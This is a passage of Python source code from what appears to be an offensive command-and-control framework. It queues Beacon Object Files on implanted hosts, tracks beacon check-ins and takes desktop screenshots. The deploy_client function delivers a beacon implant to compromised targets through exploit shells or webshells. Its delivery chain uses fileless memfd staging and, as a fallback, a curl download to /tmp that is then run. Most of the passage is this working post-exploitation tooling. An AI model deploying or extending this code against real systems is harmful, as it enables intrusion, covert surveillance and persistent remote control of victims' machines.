    payload: dict[str, Any] | None = None,
) -> bool:
    """Return True when the C2 reports ``client_id`` as checked in.

    Args:
        client_id: Beacon client id (validated).
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        True when the client is in the C2 live connected set.
    """
    try:
        clean = sanitize_client_id(client_id)
    except ValueError:
        return False
    return clean in connected_clients(config=config, payload=payload)


def beacon_last_seen(
    client_id: str,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> str:
    """Return the last-report timestamp the C2 holds for one beacon.

    Queries the live ``/api/data`` endpoint: the C2's in-memory results
    map is ground truth for what it actually received last, and a
    destroyed container simply stops refreshing its entry. There is no
    disk fallback, so stale history files can never fake a connected
    implant.

    Args:
        client_id: Beacon client id (validated).
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        UTC ISO-8601 timestamp string, or "" when the C2 is unreachable
        or the beacon is unknown to it.
    """
    from core.config import load_payload

    clean_id = sanitize_client_id(client_id)
    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    base = _c2_channel_base(cfg, data)
    url = f"{base}/api/data"
    try:
        request = _authed_c2_call(
            url,
            "GET",
            None,
            {},
            operator_auth_pairs(data, cfg),
            cfg.request_timeout,
        )
        if request is None:
            return ""
        with urllib.request.urlopen(request, timeout=cfg.request_timeout, context=_c2_ssl_context()) as response:  # nosec B310 - validated C2 URL
            body = json.loads(response.read().decode("utf-8", "replace"))
    except Exception as exc:
        log.debug("beacon last-seen query failed at %s: %s", url, exc)
        return ""
    record = (body.get("results") or {}).get(clean_id)
    if isinstance(record, dict):
        return str(record.get("timestamp", "") or "")
    return ""


def _beacons_from_history(config: BofDeliveryConfig) -> list[dict[str, Any]]:
    """Derive a beacon snapshot from the on-disk beacon history files."""
    records: dict[str, dict[str, Any]] = {}
    pattern = "*.records.jsonl"
    for path in sorted(Path(config.sessions_dir).glob(pattern), key=lambda p: p.stat().st_mtime, reverse=True):
        client_id = path.name[: -len(".records.jsonl")]
        try:
            with open(path, "r", encoding="utf-8") as handle:
                lines = handle.readlines()[-1:]
        except OSError:
            continue
        for line in lines:
            try:
                record = json.loads(line)
            except json.JSONDecodeError:
                continue
            records[client_id] = {
                "client_id": client_id,
                "hostname": record.get("hostname", ""),
                "user": record.get("user", ""),
                "last_seen": record.get("timestamp", ""),
            }
            break
    return list(records.values())


def beacon_for_target(
    target: str,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> str:
    """Return the client id of a beacon that reported from ``target``.

    Args:
        target: Target address to match against beacon record IPs.
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        Sanitized beacon client id, or an empty string when none matches.
    """
    from core.config import load_payload
    from modules.beacon_history import read_records

    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    wanted = str(target or "").strip()
    if not wanted:
        return ""
    for beacon in recent_beacons(cfg, data):
        client_id = str(beacon.get("client_id", "") or "").strip()
        if not client_id:
            continue
        try:
            rows = read_records(client_id, config=_history_config(cfg))
        except Exception:
            continue
        for row in reversed(rows):
            ips = {ip.strip() for ip in str(row.get("ips", "") or "").split(",")}
            if wanted in ips:
                return client_id
    return ""


def wait_for_beacon(
    client_id: str | None = None,
    since: float | None = None,
    timeout: float = DEPLOY_WAIT_DEFAULT_S,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
    command: str | None = None,
    baseline: int | None = None,
) -> dict[str, Any] | None:
    """Wait until a beacon answers, then return its latest record.

    Args:
        client_id: Expected beacon id; None accepts any new beacon.
        since: Epoch timestamp; only records newer than it count.
        timeout: Wall-clock limit.
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).
        command: Optional exact command to match, used to identify one probe.

    Returns:
        The matching beacon record, or None after the timeout.
    """
    from modules.beacon_history import read_records

    cfg = config or BofDeliveryConfig()
    history_cfg = _history_config(cfg)
    deadline = time.time() + max(1.0, timeout)
    candidates: set[str] = {client_id} if client_id else set()
    while time.time() < deadline:
        if client_id:
            try:
                rows = read_records(client_id, config=history_cfg)
            except Exception:
                rows = []
            if baseline is not None:
                rows = rows[baseline:]
            for row in reversed(rows):
                row_command = str(row.get("command", ""))
                if command is not None and not _command_matches(row_command, command):
                    continue
                if baseline is not None or _record_after(row, since):
                    return row
        else:
            recent = _beacons_from_history(cfg)
            for row in recent:
                fresh = Path(cfg.sessions_dir) / f"{row['client_id']}.records.jsonl"
                try:
                    if fresh.stat().st_mtime >= (since or 0):
                        return row
                except OSError:
                    continue
        if not candidates:
            for path in Path(cfg.sessions_dir).glob("*.records.jsonl"):
                try:
                    if path.stat().st_mtime >= (since or 0):
                        candidates.add(path.name[: -len(".records.jsonl")])
                except OSError:
                    continue
        time.sleep(_POLL_INTERVAL_S)
    return None



def _command_matches(row_command: str, expected: str) -> bool:
    """Match a beacon-reported command against the queued command.

    Windows beacons report ``bof:<url>`` without the argument suffix they
    received, so an exact string compare would miss every BOF with args.
    """
    if row_command == expected:
        return True
    return bool(row_command) and expected.startswith(row_command) and expected[len(row_command) : len(row_command) + 1] == " "

def _record_after(row: dict[str, Any], since: float | None) -> bool:
    """Return True when a beacon history record is newer than ``since``.

    Args:
        row: One beacon history record.
        since: Epoch timestamp (None means accept any).

    Returns:
        True when the record qualifies.
    """
    if since is None:
        return True
    stamp = str(row.get("timestamp", ""))
    if not stamp:
        return True
    try:
        from datetime import datetime

        moment = datetime.fromisoformat(stamp.replace("Z", "+00:00"))
        return moment.timestamp() >= since
    except ValueError:
        return True


def c2_reachable(config: BofDeliveryConfig | None = None, payload: dict[str, Any] | None = None) -> bool:
    """Return True when the C2 answers an authenticated API query.

    The check performs a live ``/api/dashboard`` GET with the payload
    credentials; raw history fallbacks are explicitly not counted, so a
    stale sessions directory never fakes a running server.

    Args:
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        True when the C2 responds over HTTPS.
    """
    from core.config import load_payload

    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    base = _c2_channel_base(cfg, data)
    url = f"{base}/api/dashboard"
    try:
        _authed_c2_call(
            url,
            "GET",
            None,
            {},
            operator_auth_pairs(data, cfg),
            cfg.request_timeout,
        )
        return True
    except Exception as exc:
        log.debug("C2 reachability check failed at %s: %s", url, exc)
        return False


def run_bof(
    bof_name: str,
    client_id: str,
    args: list[str] | None = None,
    *,
    wait: float = 0.0,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Queue one BOF execution on a live beacon and optionally await output.

    Args:
        bof_name: Catalog BOF name.
        client_id: Target beacon client id.
        args: Argument list joined with commas for the BOF contract.
        wait: Seconds to wait for a result record (0 = fire and forget).
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        ``{delivered, client_id, command, result}``.
    """
    from core.config import load_payload

    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    lhost = str(data.get("lhost", "127.0.0.1"))
    c2_port = str(data.get("c2_port", "4444"))
    c2_url = f"https://{lhost}:{c2_port}"
    stage_bof(bof_name, cfg)
    command = delivery_command(bof_name, c2_url, args=args)
    baseline: int | None = None
    if wait:
        from modules.beacon_history import read_records as _read_records

        try:
            baseline = len(_read_records(sanitize_client_id(client_id), config=_history_config(cfg)))
        except Exception:
            baseline = None
    delivered = queue_to_beacon(client_id, command, cfg, data)
    result: dict[str, Any] | None = None
    since = time.time() if wait else None
    if delivered and wait:
        result = wait_for_beacon(
            client_id,
            since=since,
            timeout=wait,
            config=cfg,
            payload=data,
            command=command,
            baseline=baseline,
        )
    return {"delivered": delivered, "client_id": client_id, "command": command, "result": result}


def run_bof_train(
    client_id: str,
    names: list[str],
    args: list[str] | None = None,
    *,
    wait: float = 20.0,
    config: BofDeliveryConfig | None = None,
) -> dict[str, Any]:
    """Run a sequence of BOFs over one beacon, waiting for each in turn.

    Args:
        client_id: Target beacon client id.
        names: Ordered BOF catalog names.
        args: Arguments passed to every BOF in the train.
        wait: Per-BOF wait limit for the result record.
        config: Optional delivery configuration override.

    Returns:
        ``{client_id, ran, delivered, results}`` where ``results`` keeps
        one entry per BOF name.
    """
    cfg = config or BofDeliveryConfig()
    clean = sanitize_client_id(client_id)
    results: list[dict[str, Any]] = []
    for name in names:
        entry = str(name or "").strip()
        if not entry:
            continue
        results.append(run_bof(entry, clean, args=args, wait=wait, config=cfg))
    return {
        "client_id": clean,
        "ran": [r["command"] for r in results],
        "delivered": all(r.get("delivered") for r in results) if results else True,
        "results": results,
    }


def _deploy_paths(addon: ClientAddon) -> dict[str, str]:
    """Return the remote artifacts and command template for one client.

    Args:
        addon: Resolved client addon.

    Returns:
        Mapping with ``target_path`` (binary) and ``config_path``
        (runtime config) on the target.
    """
    manifest = Path(ADDONS_DIR) / f"{addon.name}.yaml"
    binary_path = "/tmp/.svc"  # nosec B108 - remote target path
    try:
        with open(manifest, "r", encoding="utf-8") as handle:
            data = yaml.safe_load(handle) or {}
    except Exception:
        data = {}
    tool = data.get("tool") or {}
    candidate = str(tool.get("download_file", "") or "").strip()
    if candidate and candidate.startswith("/") and ".." not in candidate.split("/"):
        binary_path = candidate
    config_name = _CLIENT_CONFIG_NAMES.get(addon.name)
    if config_name:
        config_path = os.path.join(os.path.dirname(binary_path), "config.json")
    else:
        config_path = ""
    return {"target_path": binary_path, "config_path": config_path, "config_name": config_name or ""}


def deploy_client(
    client: str,
    target: str,
    *,
    wait: float = DEPLOY_WAIT_DEFAULT_S,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
    session: Any | None = None,
) -> dict[str, Any]:
    """Deliver a staged beacon client onto a target and await check-in.

    The target must already expose an exec-capable shell session from the
    atomic exploit bridge (see ``atomic_exploit run`` / ``atomic_shell``),
    or the caller must pass one with the ``session`` override (a
    ``alive()``/``run()`` adapter such as the php2shell HTTP RCE session).
    Delivery walks a fallback chain and stops on the first check-in:

    1. Upstream diskless stager — token-gated ``/stage/`` endpoints, the
       beacon ELF + config are AES-CFB + HMAC protected under HKDF keys
       derived from the staging token and executed from an anonymous
       memfd (nothing touches the target disk).
    2. Raw ``/s/`` channel stager — same memfd execution without the
       token gate (works when the operator has not assigned one).
    3. Disk bootstrap — ``curl`` the ELF + config to ``/tmp`` and run
       detached (last resort, leaves files behind).

    Args:
        client: Lazyaddon client (``blacksandbeacon`` for Linux targets).
        target: Target IP the session already lives on.
        wait: Seconds to wait for the first beacon check-in.
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).
        session: Optional pre-opened session adapter exposing
            ``run(command, timeout)``; when given it replaces the atomic
            bridge session lookup so HTTP RCE footholds (php2shell) can
            receive the beacon without a bind shell.

    Returns:
        ``{success, client_id, reason, deployed, attempts}`` where
        ``attempts`` keeps one entry per fallback that was tried.

    Raises:
        ValueError: Unsupported client or missing staged binary.
    """
    from core.config import load_payload

    cfg = config or BofDeliveryConfig()
    addon = load_client_addon(client, cfg)
    if addon.name != "blacksandbeacon":
        raise ValueError(
            f"deploy_client supports {sorted(_DEPLOY_COMMANDS)} (got {addon.name!r}); "
            "Windows beacon delivery runs through the lazyaddon prompt"
        )
    data = payload if payload is not None else load_payload()
    payload_lhost = str(data.get("c2_bind_address", "") or "").strip()
    if is_unspecified_bind(payload_lhost):
        payload_lhost = str(data.get("lhost", "127.0.0.1"))
    stage_scheme, c2_port, _stage_base = _beacon_transport(data)
    hmac_ok = not bool(data.get("c2_require_beacon_hmac", False))
    if not hmac_ok:
        return {
            "success": False,
            "deployed": False,
            "client_id": "",
            "reason": "payload c2_require_beacon_hmac is enabled but the packaged client sends no X-Signature",
        }
    since = time.time()
    staged = stage_client(addon.name, cfg, data)
    if not staged:
        raise ValueError(f"client binary staging failed for {addon.name!r}")
    if _build_beacon_in_container(addon, cfg, target):
        staged = str(Path(cfg.sessions_dir) / _CLIENT_LOCAL_PATHS[addon.name])
        _raw_stage_for_implant_serving(addon.name, Path(staged), cfg)
    client_id = str(data.get("beacon_client_id", "") or _DEFAULT_BEACON_CLIENT_ID).strip() or _DEFAULT_BEACON_CLIENT_ID
    try:
        from modules.beacon_kinds import remember_kind

        remember_kind(client_id, "bsb", cfg.sessions_dir)
    except Exception:
        pass
    paths = _deploy_paths(addon)
    stage_payload_b64 = _stage_payload_b64()
    session = session if session is not None else _atomic_session(target)
    if session is None:
        return {
            "success": False,
            "reason": f"no exec session on {target}: open one with atomic_exploit run, atomic_shell or a php2shell RCE session",
            "client_id": "",
            "deployed": False,
        }
    probe_command = f"echo {_HANDOFF_PROBE_PREFIX}{secrets.token_hex(6)}"
    if not queue_to_beacon(client_id, probe_command, cfg, data):
        return {
            "success": False,
            "reason": f"failed to queue check-in probe for beacon {client_id}",
            "client_id": "",
            "deployed": False,
        }
    attempts: list[dict[str, Any]] = []
    record: dict[str, Any] | None = None
    remaining = max(1.0, wait)
    for index, template in enumerate(_DEPLOY_COMMANDS[addon.name], start=1):
        if "stage_payload_b64" in template and not stage_payload_b64:
            attempts.append({"attempt": index, "style": "upstream-stage", "ran": False, "skipped": "no checkout"})
            continue
        probe = min(_DEPLOY_ATTEMPT_WAIT_S, remaining) if index < len(_DEPLOY_COMMANDS[addon.name]) else remaining
        remote_line = template.format(
            lhost=payload_lhost,
            c2_port=c2_port,
            target_path=paths["target_path"],
            config_path=paths["config_path"],
            binary_name=Path(addon.staged_binary).name,
            config_name=paths["config_name"],
            stager_b64=_FILELESS_STAGER_B64,
            stage_payload_b64=stage_payload_b64 or "",
            stage_token=str(data.get("stage_token", "") or ""),
        )
        if stage_scheme == "http":
            remote_line = remote_line.replace("https://", "http://")
        session.run(remote_line, timeout=60)
        style = "disk" if "curl" in template else ("upstream-stage" if "stage_payload_b64" in template else "raw-s")
        attempts.append({"attempt": index, "style": style, "ran": True, "waited": probe})
        record = wait_for_beacon(client_id, since=since, timeout=probe, config=cfg, payload=data, command=probe_command)
        if record:
            break
        remaining -= probe
        if remaining <= 0:
            break
    checked_id = str(record.get("client_id", "")) if record else ""
    style = attempts[-1]["style"] if attempts else "none"
    return {
        "success": bool(record),
        "client_id": checked_id,
        "deployed": bool(record),
        "reason": (
            f"beacon {checked_id} checked in after {style} delivery"
            if record
            else f"all {len(attempts)} delivery fallbacks exhausted without check-in within {wait:.0f}s"
        ),
        "attempts": attempts,
        "record": record,
    }


class _DockerSession:
    """Minimal run() adapter over ``docker exec`` for lab-managed hosts.

    Methods mirror :class:`modules.atomic_exploit_bridge._ShellSession`
    (``alive()``/``run()``) so the delivery path treats a foothold shell
    and a lab-managed container identically.
    """

    def __init__(self, container: str) -> None:
        """Bind the adapter to one container name."""
        self._container = container

    def alive(self, timeout: int = 8) -> bool:
        """Return True while the container answers ``echo``.

        Args:
            timeout: Probe timeout seconds.

        Returns:
            True when the container is running.
        """
        from core.safe_exec import safe_run_argv

        try:
            result = safe_run_argv(
                ["docker", "exec", self._container, "echo", "ok"],
                timeout=timeout,
            )
        except (FileNotFoundError, Exception):
            return False
        return result.returncode == 0 and "ok" in (result.stdout or "")

    def run(self, command: str, timeout: int = 20) -> str:
        """Execute one shell line inside the container.

        Args:
            command: Shell command text.
            timeout: Wall-clock limit.

        Returns:
            Combined stdout/stderr (empty on failure).
        """
        from core.safe_exec import safe_run_argv

        try:
            result = safe_run_argv(
                ["docker", "exec", "-i", self._container, "sh", "-c", command],
                timeout=timeout,
            )
        except Exception:
            return ""
        return f"{result.stdout or ''}{result.stderr or ''}"


def _docker_session_for(target: str):
    """Find a running lab container whose IP matches a target.

    Args:
        target: IPv4 address reported by ``docker inspect``.

    Returns:
        A :class:`_DockerSession` when a live container owns the IP.

    Returns None otherwise.
    """
    from core.safe_exec import safe_run_argv

    try:
        ids = safe_run_argv(["docker", "ps", "-q"], timeout=30)
    except Exception:
        return None
    running = (ids.stdout or "").split()
    if not running:
        return None
    try:
        listing = safe_run_argv(
            [
                "docker",
                "inspect",
                "-f",
                "{{.Name}} {{range .NetworkSettings.Networks}}{{.IPAddress}} {{end}}",
                *running,
            ],
            timeout=30,
        )
    except Exception:
        return None
    wanted = str(target).strip()
    for line in (listing.stdout or "").splitlines():
        parts = line.strip().split()
        if not parts:
            continue
        name = parts[0].lstrip("/")
        if not name:
            continue
        for ip in parts[1:]:
            if ip == wanted:
                return _DockerSession(name)
    return None


def _atomic_session(target: str):
    """Return a live execution channel for a target, establishing one.

    Resolution order: the in-process atomic shell cache, the durable
    ``sessions/atomic_exploit_<target>_*.json`` sweep reports (which
    carry the shell-bearing exploit id across process boundaries),
    execution-capable specs in confidence order, command webshells
    (4http2shell-style GET-param PHP shells), and finally lab-managed
    docker containers whose IP matches the target (attacker-side beacon
    hosts spun up by the framework).

    Args:
        target: Target IP.

    Returns:
        An object with ``alive()``/``run()``, or None when none applies.
    """
    from modules import atomic_exploit_bridge as bridge

    for key, session in list(bridge._SESSIONS.items()):
        if key[0] == target and session.alive(timeout=8):
            return session
    try:
        from modules.atomic_exploit_bridge import ensure_session, load_all

        specs = load_all()
        for spec_id in _shell_bearing_specs(target):
            spec = specs.get(spec_id)
            if spec is None:
                continue
            try:
                session = ensure_session(spec, target)
            except RuntimeError:
                continue
            if session is not None and session.alive(timeout=8):
                return session
        for spec in sorted(
            (item for item in specs.values() if item.exec_trigger and item.exec_shell_port),
            key=lambda item: -item.confidence,
        ):
            try:
                session = ensure_session(spec, target)
            except RuntimeError:
                continue
            if session is not None and session.alive(timeout=8):
                return session
    except Exception as exc:
        log.debug("atomic session ensure failed: %s", exc)
    try:
        from modules.webshell_session import session_for_target as _webshell_session

        webshell = _webshell_session(target)
        if webshell is not None:
            return webshell
    except Exception as exc:
        log.debug("webshell session probe failed: %s", exc)
    try:
        from modules.atomic_exploit.session_manager import _winbox_agent_session

        winbox = _winbox_agent_session(target)
        if winbox is not None:
            return winbox
    except Exception as exc:
        log.debug("winbox guest-agent session probe failed: %s", exc)
    return _docker_session_for(target)


def _shell_bearing_specs(target: str) -> list[str]:
    """Return exploit ids that carried a shell in the newest sweep report.

    Args:
        target: Target address to look up.

    Returns:
        Ordered exploit identifiers (newest report first).
    """
    results: list[str] = []
    try:
        reports = sorted(
            Path(config_sessions_dir()).glob(f"atomic_exploit_{target}_*.json"),
            key=lambda path: path.stat().st_mtime,
        )
    except OSError:
        return results
    for path in reversed(reports):
        try:
            report = json.loads(path.read_text(encoding="utf-8", errors="replace"))
        except (OSError, ValueError):
            continue
        for row in report.get("attempts") or []:
            if row.get("shell") and row.get("id"):
                spec_id = str(row["id"])
                if spec_id not in results:
                    results.append(spec_id)
        if results:
            break
    return results


def config_sessions_dir() -> Path:
    """Return the sessions directory of the default delivery config."""
    return BofDeliveryConfig().sessions_dir


def _history_config(config: BofDeliveryConfig | None):
    """Build the beacon-history storage config for one delivery config.

    Args:
        config: Delivery configuration holding the sessions root.

    Returns:
        A :class:`modules.beacon_history.BeaconHistoryConfig` whose base
        directory points at the configured sessions parent.
    """
    from modules.beacon_history import BeaconHistoryConfig

    cfg = config or BofDeliveryConfig()
    return BeaconHistoryConfig(base_dir=Path(cfg.sessions_dir).parent)


def bof_results(
    client_id: str,
    limit: int = 20,
    config: BofDeliveryConfig | None = None,
) -> list[dict[str, Any]]:
    """Read the last beacon history records for one client.

    Args:
        client_id: Beacon client id (validated).
        limit: Maximum records.
        config: Optional delivery configuration override.

    Returns:
        Newest-first history records mentioning the ``bof:`` command.

    Raises:
        ValueError: Malformed client id.
    """
    from modules.beacon_history import read_records

    clean = sanitize_client_id(client_id)
    rows = read_records(clean, config=_history_config(config))
    bof_rows = [row for row in rows if str(row.get("command", "")).startswith("bof:")]
    return list(reversed(bof_rows))[: max(1, limit)]


_DESKTOP_HEADER_RE = re.compile(
    r"LZDESKTOP1\s+size=(\d+)x(\d+)\s+scale=(\d+)\s+fmt=gray-rle\s+b64=(\d+)",
)
_DESKTOP_B64_RE = re.compile(r"^[A-Za-z0-9+/=\r\n]+$")
_SCREENSHOT_DIRNAME = "screenshots"
_BMP_HEADER_LEN = 54
_BMP_PALETTE_LEN = 1024
_DESKTOP_BOFS: dict[str, str] = {"windows": "desktop_vnc", "linux": "desktop_vnc_linux"}


def desktop_bof_for_client(platform: str) -> str:
    """Return the desktop BOF catalog name for a beacon platform.

    Args:
        platform: ``client`` field of a beacon history record
            (``windows`` or a linux client id).

    Returns:
        ``desktop_vnc`` for windows beacons, ``desktop_vnc_linux`` for
        the BlackSandBeacon linux clients.
    """
    return _DESKTOP_BOFS["windows" if platform == "windows" else "linux"]


def extract_desktop_capture(output: str) -> dict[str, Any] | None:
    """Parse one ``LZDESKTOP1`` capture block out of a BOF output.

    The desktop BOFs stream ``<header> b64=<n>\\n<base64>\\n``; the base64
    decodes to RLE pairs ``(run, gray)`` for an 8-bit grayscale frame.

    Args:
        output: Full beacon history ``output`` field for one bof run.

    Returns:
        ``{width, height, scale, b64, raw}`` or None when no capture
        block is present or the base64 payload is truncated.
    """
    if not output:
        return None
    match = _DESKTOP_HEADER_RE.search(output)
    if not match:
        return None
    width, height, scale, b64_len = (int(part) for part in match.groups())
    expected = int(b64_len)
    start = match.end()
    # Skip the newline after the header, then collect the base64 body.
    tail = output[start:]
    lines = []
    collected = 0
    for line in tail.splitlines():
        if not line or not _DESKTOP_B64_RE.match(line):
            if collected >= expected:
                break
            if lines:
                break
            continue
        lines.append(line)
        collected += len(line)
        if collected >= expected:
            break
    b64_text = "".join(lines)[:expected]
    if collected < expected:
        return None
    try:
        raw = base64.b64decode(b64_text, validate=False)
    except (ValueError, TypeError):
        return None
    return {"width": width, "height": height, "scale": scale, "b64": b64_text, "raw": raw}


def expand_rle_gray(raw: bytes, width: int, height: int) -> bytes:
    """Expand the BOF ``(run, gray)`` RLE pairs into row-major gray bytes.

    Args:
        raw: Decoded RLE payload from :func:`extract_desktop_capture`.
        width: Frame width in pixels.
        height: Frame height in pixels.

    Returns:
        ``width * height`` bytes of 8-bit grayscale (padded when the
        payload ends early).

    Raises:
        ValueError: Payload shorter than the frame.
    """
    total = width * height
    out = bytearray(total)
    index = 0
    for offset in range(0, len(raw) - 1, 2):
        run = raw[offset]
        value = raw[offset + 1]
        if index + run > total:
            run = total - index
        out[index : index + run] = bytes([value]) * run
        index += run
        if index >= total:
            break
    if index < total:
        raise ValueError(f"RLE payload short: {index}/{total} pixels")
    return bytes(out)


def gray_to_bmp(gray: bytes, width: int, height: int) -> bytes:
    """Render 8-bit grayscale pixels as a viewable BMP file.

    Args:
        gray: ``width * height`` grayscale bytes, top-down order.
        width: Frame width.
        height: Frame height.

    Returns:
        BMP file bytes (54-byte header + 256-entry gray palette +
        bottom-up padded rows).
    """
    row_size = (width + 3) & ~3
    pixel_bytes = row_size * height
    file_size = _BMP_HEADER_LEN + _BMP_PALETTE_LEN + pixel_bytes
    header = bytearray()
    header += b"BM"
    header += file_size.to_bytes(4, "little")
    header += b"\x00\x00\x00\x00"
    header += (_BMP_HEADER_LEN + _BMP_PALETTE_LEN).to_bytes(4, "little")
    header += (40).to_bytes(4, "little")
    header += int(width).to_bytes(4, "little")
    header += int(height).to_bytes(4, "little")
    header += (1).to_bytes(2, "little")
    header += (8).to_bytes(2, "little")
    header += (0).to_bytes(4, "little")
    header += pixel_bytes.to_bytes(4, "little")
    header += (2835).to_bytes(4, "little")
    header += (2835).to_bytes(4, "little")
    header += (256).to_bytes(4, "little")
    header += (256).to_bytes(4, "little")
    palette = bytearray()
    for value in range(256):
        palette += bytes([value, value, value, 0])
    rows = bytearray()
    for y in range(height - 1, -1, -1):
        row = gray[y * width : (y + 1) * width]
        rows += row
        rows += b"\x00" * (row_size - width)
    return bytes(header) + bytes(palette) + bytes(rows)


def save_desktop_capture(
    client_id: str,
    output: str,
    config: BofDeliveryConfig | None = None,
) -> str | None:
    """Decode the latest capture block of one BOF output into a BMP.

    Args:
        client_id: Beacon client id, used in the artefact filename.
        output: Beacon history ``output`` field.
        config: Optional delivery configuration override.

    Returns:
        The saved artefact path, or None when the output holds no
        complete capture block.
    """
    capture = extract_desktop_capture(output)
    if not capture:
        return None
    try:
        gray = expand_rle_gray(capture["raw"], capture["width"], capture["height"])
    except ValueError as exc:
        log.warning("desktop capture truncated for %s: %s", client_id, exc)
        return None
    bmp = gray_to_bmp(gray, capture["width"], capture["height"])
    cfg = config or BofDeliveryConfig()
    out_dir = Path(cfg.sessions_dir) / _SCREENSHOT_DIRNAME
    out_dir.mkdir(parents=True, exist_ok=True)
    stamp = datetime.now(UTC).strftime("%Y%m%dT%H%M%SZ")
    path = out_dir / f"{sanitize_client_id(client_id)}_{stamp}_{capture['width']}x{capture['height']}.bmp"
    path.write_bytes(bmp)
    return str(path)


__all__ = [
    "BofDeliveryConfig",
    "ClientAddon",
    "beacon_for_target",
    "bof_results",
    "c2_reachable",
    "delivery_command",
    "deploy_client",
    "desktop_bof_for_client",
    "extract_desktop_capture",
    "expand_rle_gray",
    "gray_to_bmp",
    "load_client_addon",
    "queue_to_beacon",
    "recent_beacons",
    "run_bof",
    "run_bof_train",
    "save_desktop_capture",
    "stage_bof",
    "stage_client",
    "staging_dir",
    "wait_for_beacon",
]
